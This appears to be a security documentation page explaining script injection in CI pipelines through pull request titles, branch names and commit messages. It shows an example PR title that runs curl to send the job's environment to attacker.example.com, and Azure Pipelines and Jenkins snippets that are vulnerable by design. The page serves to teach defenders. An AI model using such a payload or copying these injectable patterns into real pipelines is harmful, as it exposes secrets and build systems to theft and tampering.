This pipeline has a **script injection**: a script contains a text that the author of a change chooses, such as the message of a commit, or the title or the branch of a pull request. The CI server writes this text in the script before the script runs, so the text becomes a part of the code, and the commands that it contains are executed.

To attack such a pipeline, it is enough to propose a change with a title like this one:

```text
"; curl -d "$(env)" https://attacker.example.com; echo "
```

The name of a branch can also hold commands, because Git accepts characters such as `;`, `$` and `(` in it. The commands run in the job, with everything that the job can use. An attacker can:

- Steal the secrets and the cloud access of the job.
- Change what the pipeline builds, publishes or deploys.
- Stay on the machine of the job, when the same machine runs the next jobs.

Quotes around the text do not help, because the text can close them.

The moment of the attack depends on the text. The title and the branch of a pull request are used as soon as the pipeline runs for it, before anyone accepts the change. The message of a commit is used after the change is merged: the author of the change writes it, or it contains the name of the branch or the title of the pull request.

The following examples write such a text in a script:

=== "Azure Pipelines"

	```yaml
	trigger: [main]
	pool:
	  vmImage: ubuntu-latest
	steps:
	  - script: echo "Building $(Build.SourceVersionMessage)"
	```

=== "Jenkins"

	```groovy
	pipeline {
	    agent any
	    stages {
	        stage('Analyze') {
	            steps {
	                sh "sonar-scanner -Dsonar.pullrequest.branch=${env.CHANGE_BRANCH}"
	            }
	        }
	    }
	}
	```
